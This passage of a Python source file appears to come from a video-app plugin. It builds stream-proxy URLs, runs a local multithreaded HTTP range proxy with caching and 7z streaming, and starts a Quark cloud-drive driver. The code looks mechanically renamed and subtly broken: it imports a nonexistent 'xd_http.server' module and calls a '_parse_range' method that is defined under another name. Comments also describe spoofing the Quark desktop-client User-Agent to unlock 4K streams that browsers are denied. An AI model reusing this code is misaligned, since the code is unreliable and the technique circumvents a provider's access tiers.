        # 百度链路维持原样（用户实测正常）：key=quark&type=quark + header
            parts +=["chunk=%d"%chunk ,"key=quark","type=quark"]
            if h :
                parts .append ("header="+urllib .parse .quote (xd_jdumps (h ),safe =""))
        else :
        # [换血-龙龙网盘夸克GO] 内置 GO(fishgo) 靠 header JSON 传 Cookie/UA 给分片鉴权；
        # 统一 url+thread+chunk+header，绝不加 key=quark&type=quark（fishgo 不认，会加载失败）。
        # file/download 登录态直链靠这里的 header 鉴权，否则 403 转圈。
            parts .append ("chunk=%d"%chunk )
            if h :
                parts .append ("header="+urllib .parse .quote (xd_jdumps (h ),safe =""))
        return xd_GO_BASE +"?"+"&".join (parts )
        # [普通壳兼容] GO 离线后统一优先走插件自起 HTTP(/s/) —— 实测普通壳(臻品/Fongmi)
        # 能访问插件自起端口，且 /s/ 不依赖 App 的 Java 流透传补丁，稳定可播。
        # App 内置代理(/proxy)在部分壳子因缺该补丁返回 500，故降为最后兜底：
        #   proxy_mode=app → 强制 App 代理优先；local → 只用自起 HTTP；auto(默认) → 自起 HTTP 优先。
    def _try_local ():
        try :
            _p =xd_LocalStreamProxy .instance ()
            _s =_p .register (url ,h ,refresh =refresh ,threads =thread )
            if _s :
                return _p .base_url ()+"/s/"+_s 
        except Exception as _e :
            xd_log ("自起HTTP注册失败",str (_e )[:120 ])
        return ""

    def _try_app ():
        if xd_APP_PROXY ["mode"]=="local":
            return ""
        try :
            return xd_app_proxy_url (url ,h ,thread ,chunk )
        except Exception as _e :
            xd_log ("App代理构造失败",str (_e )[:80 ])
        return ""

        # app 模式：App 代理优先；否则（auto/local）自起 HTTP 优先
    if xd_APP_PROXY ["mode"]=="app":
        _u =_try_app ()or _try_local ()
    else :
        _u =_try_local ()or _try_app ()
    if _u :
        return _u 
    return url 



    # =====================================================================
    # 本地多线程代理 LocalStreamProxy（移植自网盘聚合参考实现第 1392-2060 行）
    # 差别：去掉对 Config.PROXY_* 与 requests 的依赖——并发/超时取本文件 _MT
    # （thread=16、timeout=30），块大小等就地取常量；上游拉取复用本文件的
    # http_stream（requests 线程本地 Session，缺失时 urllib 兜底），连接复用
    # 靠 http_stream 的线程本地 Session，不再另建 requests Session 池。
    # 工作方式：播放器像播普通 http 直链一样访问 http://127.0.0.1:<port>/s/<sid>，
    # 本类在 Python 侧按 64KB 块多线程 Range 拉上游（首屏单连接先拉 192KB 快起播，
    # 其余块 W 线程并发填缓冲；慢块 hedge 重拉；401/403/410/412 调 refresh 重取链）。
    # 懒启动：只在 build_mt_url 第一次注册时起服务（127.0.0.1:0 自动选端口），
    # daemon 线程，不阻塞 Spider init/home/search/category。
    # 注意：不要与文件里已有的 mt_proxy_handle / Spider.localProxy 混淆——那是靠
    # App 的旧 proxy 桥接 Java 代理转 Python localProxy 的流式桥，在 5.1.6 上
    # 走不通，保留不动；本代理直接返回 App 能直接播的 http://127.0.0.1 地址。
    # =====================================================================
xd_LSP_BLOCK =65536 # 分块大小 64KB（每块一个 Range 请求）
xd_LSP_SEEK_HEAD =196608 # 首屏单连接预拉 192KB，快起播
xd_LSP_BURST_MIN =4 # 自适应并发下限
xd_LSP_BURST_MAX =28 # 自适应并发上限
xd_LSP_ADAPT_WINDOW =24 # 自适应统计滑动窗口（块数）
xd_LSP_HEDGE_AFTER =1.2 # 慢块超过 1.2 秒未回即 hedge 重拉
xd_LSP_MAX_RESCUE =4 # 单次拉流最多 hedge/救援次数
xd_LSP_CACHE_MAX_MB =64 # 块缓存上限 64MB（LRU 淘汰）
xd_LSP_CACHE_MAX_BLOCKS =4096 # 块缓存块数上限
xd_LSP_CACHE_TTL =600 # 缓存块有效期（秒）
xd_LSP_MAX_ITEMS =96 # 注册项上限（超了清最早一半）
xd_LSP_REFRESH_COOLDOWN =15 # 直链刷新冷却（秒）
xd_LSP_FETCH_RETRY =3 # 单块拉取重试次数
xd_LSP_SNIFF_BYTES =512 # 嗅探字节数
xd_LSP_HEAD_BYTES =131072 # 封装头解析读取字节数
xd_LSP_PROBE_BYTES =256 # /probe 探测字节数


class xd_LocalStreamProxy (object ):
    _inst =None 

    @classmethod 
    def instance (cls ):
        if cls ._inst is None :
            cls ._inst =cls ()
        return cls ._inst 

    def __init__ (self ):
        import threading as _th 
        import collections as _co 
        self ._th =_th 
        self ._co =_co 
        self ._srv =None 
        self ._port =0 
        self ._items ={}
        self ._seq =0 
        self ._lock =_th .Lock ()
        # 块级内存缓存（全局 LRU）：同一 sid 已拉过的块直接命中，来回拖动秒回。
        self ._cache =_co .OrderedDict ()
        self ._cache_lock =_th .Lock ()
        self ._cache_bytes =0 

        # ---------- 服务端 ----------
    def _ensure_server (self ):
        if self ._srv is not None :
            return True 
        try :
            import xd_http .server as _hs 
            import socketserver as _ss 
            outer =self 

            class _Handler (_hs .BaseHTTPRequestHandler ):
                protocol_version ="HTTP/1.1"

                def log_message (self ,*a ):
                    pass 

                def do_HEAD (self ):
                    self .do_GET ()

                def do_GET (self ):
                    outer ._handle (self )

            class _Server (_ss .ThreadingMixIn ,_hs .HTTPServer ):
                daemon_threads =True 
                allow_reuse_address =True 

            self ._srv =_Server (("127.0.0.1",0 ),_Handler )
            self ._port =self ._srv .server_address [1 ]
            self ._th .Thread (target =self ._srv .serve_forever ,
            kwargs ={"poll_interval":0.3 },daemon =True ).start ()
            xd_log ("本地代理已启动",self .base_url ())
            return True 
        except Exception as e :
            xd_log ("本地代理启动失败",str (e )[:120 ])
            self ._srv =None 
            return False 

    def base_url (self ):
        return "http://127.0.0.1:%d"%self ._port 

    def register (self ,url ,headers =None ,size =0 ,refresh =None ,threads =None ):
        if not url or not self ._ensure_server ():
            return ""
        with self ._lock :
            self ._seq +=1 
            sid ="%08x"%((self ._seq *2654435761 )&0xFFFFFFFF )
            burst =int (threads or xd_MT .get ("thread")or 16 )
            burst =max (xd_LSP_BURST_MIN ,min (xd_LSP_BURST_MAX ,burst ))
            self ._items [sid ]={"url":url ,"headers":dict (headers or {}),
            "size":int (size or 0 ),"refresh":refresh ,
            "threads":burst ,
            "_adapt":{"stats":self ._co .deque (maxlen =xd_LSP_ADAPT_WINDOW ),
            "threads":burst }}
            if len (self ._items )>xd_LSP_MAX_ITEMS :
                for k in list (self ._items .keys ())[:xd_LSP_MAX_ITEMS //2 ]:
                    self ._items .pop (k ,None )
        return sid 

    def register_z7 (self ,url ,headers =None ,meta =None ,refresh =None ):
        """注册一个 7z 解压项，返回 sid；播放器通过 /z/<sid> 读取解压后的视频。"""
        if not url or not meta or not self ._ensure_server ():
            return ""
        with self ._lock :
            self ._seq +=1 
            sid ="z%07x"%((self ._seq *2654435761 )&0x7FFFFFFF )
            self ._items [sid ]={
            "z7":xd_Z7Stream (url ,headers ,meta [0 ],meta [1 ],meta [2 ],refresh =refresh ),
            "ctype":"video/x-matroska","url":url ,
            }
            if len (self ._items )>xd_LSP_MAX_ITEMS :
                for k in list (self ._items .keys ())[:xd_LSP_MAX_ITEMS //2 ]:
                    self ._items .pop (k ,None )
        return sid 

    def _total_size (self ,it ):
        if it .get ("size"):
            return it ["size"]
        try :
            h =dict (it ["headers"])
            h ["Range"]="bytes=0-0"
            r =xd_http_stream (it ["url"],headers =h ,max_bytes =1 ,
            timeout =int (xd_MT .get ("timeout")or 30 ))
            m =re .search (r"/(\d+)\s*$",(r .headers or {}).get ("content-range")or "")
            if m :
                it ["size"]=int (m .group (1 ))
            else :
                cl =(r .headers or {}).get ("content-length")or ""
                if cl .isdigit ():
                    it ["size"]=int (cl )
            ct =(r .headers or {}).get ("content-type")
            if ct :
                it ["ctype"]=ct 
        except Exception :
            pass 
        return it .get ("size")or 0 

    @staticmethod 
    def xd_parse_range (hdr ,total ):
        start ,end =0 ,(total -1 if total else 0 )
        if hdr :
            m =re .search (r"bytes=(\d*)-(\d*)",hdr )
            if m :
                s ,e =m .group (1 ),m .group (2 )
                if s ==""and e :
                    n =int (e )
                    start =max (0 ,total -n )
                    end =total -1 
                else :
                    start =int (s or 0 )
                    end =int (e )if e else (total -1 if total else start )
        if total and end >=total :
            end =total -1 
        if end <start :
            end =start 
        return start ,end 

        # ---------- 直链过期刷新 ----------
    def _maybe_refresh (self ,it ):
        if not it .get ("refresh"):
            return False 
        lock =it .setdefault ("_rlock",self ._th .Lock ())
        with lock :
            if time .time ()-it .get ("_refreshed_at",0 )<xd_LSP_REFRESH_COOLDOWN :
                return bool (it .get ("url"))
            it ["_refreshed_at"]=time .time ()
            try :
                res =it ["refresh"]()or ("",{})
            except Exception :
                return False 
            if isinstance (res ,(list ,tuple ))and len (res )>=2 and res [0 ]:
                it ["url"]=res [0 ]
                it ["headers"]=dict (res [1 ]or {})
                it ["size"]=0 
                it .pop ("_sniffed",None )
                it ["shift"]=0 
                xd_log ("本地代理直链已刷新",str (res [0 ])[:80 ])
                return True 
            return False 

            # ---------- 上游拉流 ----------
    def _fetch_block (self ,it ,start ,end ):
        sh =int (it .get ("shift")or 0 )
        want =end -start +1 
        expected =start +sh 
        cached =self ._cache_get (it ,expected ,want )
        if cached is not None :
            it ["_cache_hits"]=it .get ("_cache_hits",0 )+1 
            self ._adapt_record (it ,10 *1024 *1024 ,False )
            return cached 
        t0 =time .monotonic ()
        throttled =False 
        timeout =int (xd_MT .get ("timeout")or 30 )
        for attempt in range (xd_LSP_FETCH_RETRY ):
            try :
                h =dict (it ["headers"])
                h ["Range"]="bytes=%d-%d"%(expected ,end +sh )
                r =xd_http_stream (it ["url"],headers =h ,max_bytes =want ,timeout =timeout )
                status =r .code or 0 
                if status in (429 ,503 ):
                    throttled =True 
                    if attempt <2 :
                        time .sleep (min (5.0 ,0.5 *(attempt +1 )))
                        continue 
                    self ._adapt_record (it ,0 ,True )
                    return b""
                if status !=206 :
                    if status in (401 ,403 ,410 ,412 )and self ._maybe_refresh (it ):
                        continue 
                        # 源站忽略 Range 回 200：只有从 0 开始的块能直接用前缀数据。
                    if status ==200 and expected ==0 and r .content and len (r .content )>=want :
                        data =bytes (r .content [:want ])
                        self ._adapt_record (it ,want /max (1e-6 ,time .monotonic ()-t0 ),throttled )
                        self ._cache_put (it ,expected ,want ,data )
                        return data 
                    self ._adapt_record (it ,0 ,status >=500 or status ==429 )
                    return b""
                cr =(r .headers or {}).get ("content-range")or ""
                m =re .match (r"bytes\s+(\d+)-(\d+)/(\d+|\*)",cr ,re .I )
                if m and int (m .group (1 ))!=expected :
                    return b""
                data =bytes (r .content or b"")[:want ]
                if len (data )>=want :
                    elapsed =max (1e-6 ,time .monotonic ()-t0 )
                    self ._adapt_record (it ,want /elapsed ,throttled )
                    self ._cache_put (it ,expected ,want ,data )
                    return data 
                    # 短包（连接中途断开）：重试补拉。
            except Exception :
                pass 
        self ._adapt_record (it ,0 ,throttled )
        return b""

    def _sniff (self ,it ):
        if "_sniffed"in it :
            return 
        it ["_sniffed"]=True 
        head =b""
        try :
            need =max (xd_LSP_SNIFF_BYTES ,xd_LSP_HEAD_BYTES )
            head =self ._fetch_range (it ,0 ,need -1 )or b""
        except Exception :
            pass 
        it ["shift"],it ["ctype"]=self ._sniff_head (head ,it .get ("url")or "")
        it ["faststart"],it ["moov_end"],it ["head_end"]=self ._parse_head_layout (
        head ,it .get ("url")or "",it .get ("ctype")or "")

    @staticmethod 
    def _sniff_head (head ,url ):
        shift ,ctype =0 ,""
        if head :
            i =head .find (b"\x1a\x45\xdf\xa3",0 ,48 )
            j =head .find (b"ftyp",0 ,48 )
            if j >=4 and not (8 <=int .from_bytes (head [j -4 :j ],"big")<=64 ):
                j =-1 
            if i >=0 and (j <4 or i <=j -4 ):
                shift ,ctype =i ,"video/x-matroska"
            elif j >=4 :
                shift =j -4 
                ctype ="video/quicktime"if head [j +4 :j +6 ]==b"qt"else "video/mp4"
            elif head [:3 ]==b"FLV":
                ctype ="video/x-flv"
            elif len (head )>=377 and head [0 ]==0x47 and head [188 ]==0x47 and head [376 ]==0x47 :
                ctype ="video/mp2t"
            elif head [:3 ]==b"ID3"or head [:2 ]in (b"\xff\xfb",b"\xff\xf3",b"\xff\xf2"):
                ctype ="audio/mpeg"
        if not ctype :
            ctype =xd_LocalStreamProxy ._ext_mime (url )
        return shift ,ctype 

    @staticmethod 
    def _ext_mime (url ):
        ext =os .path .splitext ((url or "").split ("?")[0 ].lower ())[1 ]
        return {".mp4":"video/mp4",".mkv":"video/x-matroska",".flv":"video/x-flv",
        ".ts":"video/mp2t",".m3u8":"application/vnd.apple.mpegurl",
        ".avi":"video/x-msvideo",".mov":"video/quicktime"}.get (ext ,"video/mp4")

        # ---------- 块级内存缓存（key 含上游实际偏移 expected，避免 shift 变化后命中错块） ----------
    def _cache_get (self ,it ,expected ,want ):
        key =(it .get ("url",""),expected ,want )
        now =time .time ()
        with self ._cache_lock :
            ent =self ._cache .get (key )
            if not ent :
                return None 
            data ,ts ,hits =ent 
            if now -ts >xd_LSP_CACHE_TTL :
                self ._cache .pop (key ,None )
                self ._cache_bytes -=len (data )
                return None 
            self ._cache [key ]=(data ,ts ,hits +1 )
            self ._cache .move_to_end (key )
            return data 

    def _cache_put (self ,it ,expected ,want ,data ):
        if not data :
            return 
        key =(it .get ("url",""),expected ,want )
        now =time .time ()
        limit =xd_LSP_CACHE_MAX_MB *1024 *1024 
        with self ._cache_lock :
            ent =self ._cache .get (key )
            if ent :
                self ._cache [key ]=(data ,now ,ent [2 ]+1 )
                self ._cache .move_to_end (key )
                return 
            self ._cache [key ]=(data ,now ,0 )
            self ._cache_bytes +=len (data )
            while (self ._cache_bytes >limit or len (self ._cache )>xd_LSP_CACHE_MAX_BLOCKS )and self ._cache :
                k ,(old ,_ts ,_h )=self ._cache .popitem (last =False )
                self ._cache_bytes -=len (old )

                # ---------- 自适应并发 ----------
    def _adapt_record (self ,it ,speed ,throttled ):
        ad =it .get ("_adapt")
        if not ad :
            return 
        ad ["stats"].append ((speed ,1 if throttled else 0 ))

    def _adapt_threads (self ,it ,fallback ):
        ad =it .get ("_adapt")
        if not ad :
            return fallback 
        stats =ad .get ("stats")
        cur =int (ad .get ("threads",fallback ))
        if not stats or len (stats )<max (4 ,xd_LSP_ADAPT_WINDOW //3 ):
            return max (xd_LSP_BURST_MIN ,min (xd_LSP_BURST_MAX ,cur ))
        n =len (stats )
        thr_ratio =sum (x [1 ]for x in stats )/n 
        avg_speed =sum (x [0 ]for x in stats )/n 
        new =cur 
        if thr_ratio >0.20 :
            new =int (cur *0.6 )
        elif thr_ratio <0.03 and avg_speed >65536 :
            new =int (cur *1.5 )
        new =max (xd_LSP_BURST_MIN ,min (xd_LSP_BURST_MAX ,new ))
        cur =int (round (cur *0.6 +new *0.4 ))
        cur =max (xd_LSP_BURST_MIN ,min (xd_LSP_BURST_MAX ,cur ))
        ad ["threads"]=cur 
        return cur 

        # ---------- 封装头解析（moov/mdat / MKV） ----------
    @staticmethod 
    def _parse_head_layout (head ,url ,ctype ):
        faststart ,moov_end ,head_end =False ,0 ,0 
        if not head :
            return faststart ,moov_end ,head_end 
        if ctype in ("video/mp4","video/quicktime"):
            pos ,moov_pos ,mdat_pos =0 ,-1 ,-1 
            n =len (head )
            while pos +8 <=n :
                size =int .from_bytes (head [pos :pos +4 ],"big")
                typ =head [pos +4 :pos +8 ]
                hdr =8 
                if size ==1 and pos +16 <=n :
                    size =int .from_bytes (head [pos +8 :pos +16 ],"big")
                    hdr =16 
                if size ==0 :
                    break 
                if size <hdr or pos +size >n +4096 :
                    break 
                if typ ==b"moov"and moov_pos <0 :
                    moov_pos ,moov_end =pos ,pos +size 
                elif typ ==b"mdat"and mdat_pos <0 :
                    mdat_pos =pos 
                    break 
                pos +=size 
            if moov_pos >=0 and (mdat_pos <0 or moov_pos <mdat_pos ):
                faststart =True 
                head_end =moov_end 
            elif mdat_pos >=0 :
                head_end =mdat_pos 
        elif ctype =="video/x-matroska":
            head_end =min (len (head ),65536 )
        return faststart ,moov_end ,head_end 

    def _fetch_range (self ,it ,start ,end ):
        return self ._fetch_block (it ,start ,end )

    def _pump (self ,it ,wfile ,start ,end ):
        total =end -start +1 
        if total <=0 :
            return 
        B =xd_LSP_BLOCK 
        base_w =max (1 ,min (int (it .get ("threads")or xd_MT .get ("thread")or 16 ),xd_LSP_BURST_MAX ))
        W =max (1 ,min (self ._adapt_threads (it ,base_w ),xd_LSP_BURST_MAX ))
        head =max (B ,min (total ,xd_LSP_SEEK_HEAD ))
        if start ==0 :
            hint =int (it .get ("head_end")or 0 )
            if hint >0 :
                head =max (B ,min (head ,hint +B ))
        hedge_after =xd_LSP_HEDGE_AFTER 
        max_rescue =xd_LSP_MAX_RESCUE 

        with self ._lock :
            gen =int (it .get ("_pump_gen",0 ))+1 
            it ["_pump_gen"]=gen 
        stop_evt =self ._th .Event ()

        def alive ():
            return not stop_evt .is_set ()and int (it .get ("_pump_gen",0 ))==gen 

            # 阶段 1：首屏单连接一次大 Range 拉取（只 1 次 TTFB，立即起播）。
        head_end =min (end ,start +head -1 )
        try :
            data =self ._fetch_block (it ,start ,head_end )or b""
        except Exception :
            data =b""
        if not data or not alive ():
            return 
        try :
            wfile .write (data )
            wfile .flush ()
        except Exception :
            stop_evt .set ()
            return 
        cur =start +len (data )
        if cur >end or not alive ():
            stop_evt .set ()
            return 

            # 阶段 2：剩余部分 W 线程并发填缓冲（hedge/rescue + 预读窗口）。
        nblocks =(end -cur +1 +B -1 )//B 
        if nblocks <=0 :
            return 
        prefetch =W *8 
        cond =self ._th .Condition ()
        ready ={}
        active ={}
        state ={"next":0 ,"claim":0 ,"stop":False ,"rescues":0 }

        def claim_task ():
            now =time .monotonic ()
            if not alive ():
                return None 
            if state ["claim"]<nblocks and state ["claim"]<state ["next"]+prefetch :
                idx =state ["claim"]
                state ["claim"]+=1 
                active [idx ]={"running":1 ,"started":now ,"retried":False }
                return idx ,False 
            if state ["rescues"]<max_rescue :
                candidates =[idx for idx ,meta in active .items ()
                if idx >=state ["next"]and idx not in ready 
                and not meta ["retried"]and now -meta ["started"]>=hedge_after ]
                if candidates :
                    idx =min (candidates )
                    meta =active [idx ]
                    meta ["retried"]=True 
                    meta ["running"]+=1 
                    state ["rescues"]+=1 
                    return idx ,True 
            return None 

        def worker ():
            try :
                while alive ():
                    task =None 
                    with cond :
                        while alive ()and not state ["stop"]:
                            task =claim_task ()
                            if task is not None :
                                break 
                            if state ["claim"]>=nblocks and not active :
                                return 
                            cond .wait (0.2 )
                        if not alive ()or state ["stop"]or task is None :
                            return 
                    idx ,rescued =task 
                    s =cur +idx *B 
                    e =min (end ,s +B -1 )
                    data =self ._fetch_block (it ,s ,e )or b""
                    with cond :
                        if rescued :
                            state ["rescues"]=max (0 ,state ["rescues"]-1 )
                        meta =active .get (idx )
                        if meta is not None :
                            meta ["running"]=max (0 ,meta ["running"]-1 )
                        if alive ()and not state ["stop"]and idx not in ready :
                            if data :
                                ready [idx ]=data 
                                active .pop (idx ,None )
                            elif meta is not None and meta ["running"]<=0 :
                                ready [idx ]=b""
                                active .pop (idx ,None )
                        cond .notify_all ()
            except Exception :
                pass 

        for _ in range (min (W ,nblocks )):
            self ._th .Thread (target =worker ,daemon =True ).start ()
        try :
            while alive ():
                with cond :
                    while alive ()and (state ["next"]<nblocks and state ["next"]not in ready and not state ["stop"]):
                        cond .wait (0.3 )
                    if not alive ()or state ["stop"]or state ["next"]>=nblocks :
                        break 
                    idx =state ["next"]
                    data =ready .pop (idx )
                    state ["next"]=idx +1 
                    cond .notify_all ()
                if not data :
                    break 
                wfile .write (data )
                wfile .flush ()
        except Exception :
            pass 
        finally :
            stop_evt .set ()
            with cond :
                state ["stop"]=True 
                cond .notify_all ()

                # ---------- 请求处理 ----------
    def _handle (self ,handler ):
        try :
            path =handler .path .split ("?")[0 ].strip ("/")
            parts =path .split ("/")
            if len (parts )!=2 or parts [0 ]not in ("s","probe","z"):
                handler .send_response (404 )
                handler .send_header ("Content-Length","0")
                handler .end_headers ()
                return 
            mode ,sid =parts 
            with self ._lock :
                it =self ._items .get (sid )
            if not it :
                handler .send_response (404 )
                handler .send_header ("Content-Length","0")
                handler .end_headers ()
                return 
            if mode =="z":
                z7 =it .get ("z7")
                if not z7 :
                    handler .send_response (404 );handler .send_header ("Content-Length","0");handler .end_headers ();return 
                z7 .wait (xd_LSP_PROBE_BYTES ,timeout =90 )
                total =z7 .unpack_size 
                if total <=0 :
                    handler .send_response (502 );handler .send_header ("Content-Length","0");handler .end_headers ();return 
                start ,end =self ._parse_range (handler .headers .get ("Range"),total )
                length =end -start +1 
                has_range =bool (handler .headers .get ("Range"))
                handler .send_response (206 if has_range else 200 )
                handler .send_header ("Content-Type","video/x-matroska")
                handler .send_header ("Accept-Ranges","bytes")
                handler .send_header ("Content-Length",str (length ))
                if has_range :
                    handler .send_header ("Content-Range","bytes %d-%d/%d"%(start ,end ,total ))
                handler .end_headers ()
                if handler .command =="HEAD":
                    return 
                    # 分块从解压缓存读，边解压边吐
                pos =start 
                B =xd_LSP_BLOCK 
                while pos <=end and not z7 ._stop :
                    ce =min (end ,pos +B -1 )
                    chunk =z7 .read (pos ,ce -pos +1 )
                    if not chunk :
                        break 
                    try :
                        handler .wfile .write (chunk );handler .wfile .flush ()
                    except Exception :
                        break 
                    pos +=len (chunk )
                return 
            if mode =="probe":
                body =self ._fetch_range (it ,0 ,xd_LSP_PROBE_BYTES -1 )or b""
                handler .send_response (200 if body else 502 )
                handler .send_header ("Content-Type","application/octet-stream")
                handler .send_header ("Content-Length",str (len (body )))
                handler .end_headers ()
                if body and handler .command !="HEAD":
                    handler .wfile .write (body )
                return 
            self ._sniff (it )
            total =self ._total_size (it )-int (it .get ("shift")or 0 )
            if total <=0 :
                handler .send_response (502 )
                handler .send_header ("Content-Length","0")
                handler .end_headers ()
                return 
            start ,end =self ._parse_range (handler .headers .get ("Range"),total )
            length =end -start +1 
            has_range =bool (handler .headers .get ("Range"))
            handler .send_response (206 if has_range else 200 )
            handler .send_header ("Content-Type",it .get ("ctype")or self ._ext_mime (it .get ("url")or ""))
            handler .send_header ("Accept-Ranges","bytes")
            handler .send_header ("Content-Length",str (length ))
            if has_range :
                handler .send_header ("Content-Range","bytes %d-%d/%d"%(start ,end ,total ))
            handler .end_headers ()
            if handler .command =="HEAD":
                return 
            self ._pump (it ,handler .wfile ,start ,end )
        except Exception :
            try :
                handler .send_response (500 )
                handler .send_header ("Content-Length","0")
                handler .end_headers ()
            except Exception :
                pass 



def xd_unquote_proxy_value (s ):
    """
    代理参数解码：只在 scheme 仍被编码时解一次，避免破坏 OSS 签名里的 %2F/%3D。

    OSS 签名直链的 Signature 参数含 %2F / %3D 这类必须保留的百分号编码。
    HTTP 框架解析 query 时已 unquote 过一次，若这里再解一次会把 %2F 变成 /、
    %3D 变成 =，OSS 校验签名失败返回 403 XML，播放器读到 XML 头即报
    Container Unsupported。scheme 已是明文 http(s):// 说明框架解过，绝不再解。
    """
    if not s or "%"not in s :
        return s 
    low =s .lower ()
    if low .startswith ("http://")or low .startswith ("https://"):
        return s 
    if low .startswith ("http%3a")or low .startswith ("https%3a"):
        try :
            return urllib .parse .unquote (s )
        except Exception :
            return s 
    return s 



def xd_mt_proxy_handle (params ):
    """本地代理统一入口，返回 [status, content_type, bytes, resp_headers, 0]。"""
    if params is None :
        params ={}
    if isinstance (params ,str ):
        s =params 
        st =s .strip ()
        if st .startswith ("{")and st .endswith ("}"):
            parsed =xd_jloads (st ,None )
            if isinstance (parsed ,dict ):
                params =parsed 
                s =None 
            else :
                s =None 
                # 非 JSON 字符串：s 保持原样，继续按 query 解析
        if s is not None :
            if "?"in s :
                s =s .split ("?",1 )[1 ]
            qp ={}
            for kv in s .split ("&"):
                if "="in kv :
                    k ,v =kv .split ("=",1 )
                    try :
                        qp [urllib .parse .unquote (k )]=urllib .parse .unquote (v )
                    except Exception :
                        qp [k ]=v 
            params =qp 
    if not isinstance (params ,dict ):
        return [400 ,"text/plain",b"bad params",{},0 ]
    url =params .get ("url")or ""
    # 关键修复(45GB Container Unsupported)：build_mt_url 用 quote 编码 url，
    # OSS 签名含 %2F/%3D。框架解析 query 已 unquote 一次，若这里再无条件解一次，
    # 签名被破坏→OSS 返回 403 XML→播放器读到 XML 头报 Container Unsupported。
    # _unquote_proxy_value 只在 scheme 仍被编码时才解一次，避免双重解码。
    url =xd_unquote_proxy_value (url )
    if not url :
        return [400 ,"text/plain",b"missing url",{},0 ]
    def _parse_header (hv ):
        """幂等解析 header：先当 JSON 原文解，失败才 unquote 一次，避免双重解码。"""
        if isinstance (hv ,dict ):
            return hv 
        if isinstance (hv ,str ):
            d =xd_jloads (hv ,None )
            if isinstance (d ,dict ):
                return d 
            if "%"in hv :
                try :
                    d =xd_jloads (urllib .parse .unquote (hv ),None )
                    if isinstance (d ,dict ):
                        return d 
                except Exception :
                    pass 
        return {}

    hdr =_parse_header (params .get ("header")or params .get ("headers")or {})
    rng =(params .get ("Range")or params .get ("range")or params .get ("RANGE")or "")
    if not rng :
    # 关键修复(45GB 起播)：OK影视内核可能把播放器的 Range 头合并进 header（单数，
    # 与 build_mt_url 输出一致）或 headers（复数），两处都要找。只查 headers 会漏掉
    # Range → req_range 恒为空 → 每次都限块返回开头几 MB → 播放器当成整个 45GB
    # 文件 → 时长00:00、0KB/s 转圈。
        for _hk in ("header","headers"):
            hh =_parse_header (params .get (_hk ))
            rng =(hh .get ("Range")or hh .get ("range")or hh .get ("RANGE")or "")
            if rng :
                break 
    try :
        thread =int (params .get ("thread")or xd_MT ["thread"])
        chunk =int (params .get ("chunk")or xd_MT ["chunk"])
    except Exception :
        thread ,chunk =xd_MT ["thread"],xd_MT ["chunk"]
    try :
    # 默认流式（对齐 jar）：返回 java.io.InputStream，框架补丁透传 → 边下边播。
    # 无需任何配置开关；拿不到 Java 流（非 Chaquopy/出错）自动降级整块返回。
    # 先用轻量探测拿 total（命中缓存几乎零成本）
        total =0 
        hit =xd_PROBE_CACHE .get (url )
        now =time .time ()
        if hit and now -hit [0 ]<xd_PROBE_TTL :
            total =hit [1 ]
        if total <=0 :
            try :
                pr =xd_http_stream (url ,headers =dict (hdr ,Range ="bytes=0-0"),
                max_bytes =1 ,timeout =xd_MT ["timeout"])
                m =re .search (r"/\s*(\d+)",(pr .headers or {}).get ("content-range")or "")
                if pr .code ==206 and m :
                    total =int (m .group (1 ))
                else :
                    cl =(pr .headers or {}).get ("content-length")or ""
                    if cl .isdigit ():
                        total =int (cl )
                if total >0 :
                    xd_PROBE_CACHE [url ]=(now ,total ,True ,"video/x-matroska")
            except Exception :
                pass 
        if total >0 :
            jstream =xd_java_piped_stream (
            url ,hdr ,rng or None ,total ,thread ,chunk ,xd_MT ["timeout"])
            if jstream is not None :
            # 流式不限块：Content-Range 声明播放器请求的真实完整范围，
            # 管道会一路供到 end（或播放器主动断开），不因限块中途关闭。
                st ,en =xd_parse_range (rng or None ,total )
                # 对齐 jar(C0216f.e)：带 Range → 206；不带 Range → 200(内部按 0- 推到末尾)。
                # Content-Range 必须与管道实际供数终点 en 严格一致，不能擅自声明到文件末尾：
                # 否则声明长度 > 实际字节数 → 内核读不到宣称的数据 → 判定流损坏 → 从头重载。
                status =206 if rng else 200 
                sh ={"Accept-Ranges":"bytes",
                "Content-Type":"application/octet-stream",
                "Cache-Control":"no-store"}
                if rng :
                    sh ["Content-Range"]="bytes %d-%d/%d"%(st ,en ,total )
                xd_log ("stream mode: java InputStream piped (status=%d, %d-%d/%d)"%
                (status ,st ,en ,total ))
                return [status ,"application/octet-stream",jstream ,sh ,0 ]
        status ,ctype ,body ,rheaders =xd_mt_fetch (
        url ,hdr ,thread =thread ,chunk =chunk ,req_range =rng or None )
        if not isinstance (body ,bytes ):
            body =str (body ).encode ("utf-8","ignore")
        return [status ,ctype ,body ,rheaders ,0 ]
    except Exception as e :
        xd_log ("mt_proxy fail, 降级直出",str (e )[:160 ])
        # 多线程失败时 302 回退原始直链：能播（单线程）总比一直转圈强。
        # 去掉播放器可能带上的 Range，让播放器从头按自己的方式请求。
        try :
            loc =re .sub (r"^(bytes=)?[\d]*-[\d]*$","",(rng or "")).strip ()
            return [302 ,"",b"",{"Location":url },0 ]
        except Exception :
            return [502 ,"text/plain",("proxy error: %s"%e ).encode ("utf-8"),{},0 ]


            # =====================================================================
            # 夸克网盘驱动
            # =====================================================================

xd_QUARK_HOST ="https://pan.quark.cn/"
xd_QUARK_UA =("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
"(KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36")
# 夸克桌面客户端 UA：与 CWP 原版 jar 完全一致（w.g() 里硬编码）。
# 夸克按 UA 决定码率档位：普通浏览器 UA 只给 480p；quark-cloud-drive 客户端 UA
# 才返回完整 4k/2k/超清 m3u8 与原文件直链。
xd_UA_DL =("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
"(KHTML, like Gecko) quark-cloud-drive/2.5.20 Chrome/100.0.4896.160 "
"Electron/18.3.5.4-b478491100 Safari/537.36 Channel/pckk_other_ch")
xd_CACHE_FOLDER ="ftv-cache"
xd_QK_KEEP_CK ={"__puus","_UP_A4A_11_","__uid","__kp","__pus","tfstk"}

# ---- 免登录(游客)直链播放：share_fid_token + fid 直接换公开 CDN 直链 ----
# 实测：公开分享用 pwd_id 换游客 stoken(免登录)→列目录→rich_text/preview 即返回
# dl-c-*.drive.quark.cn 直链，206 分段、6 小时有效、裸请求可播，无需 Cookie/会员。
xd_QK_RICH_PREVIEW ="https://drive.quark.cn/1/clouddrive/share/sharepage/rich_text/preview"
xd_QK_VIDEO_PREVIEW ="https://drive.quark.cn/1/clouddrive/share/sharepage/video/preview"
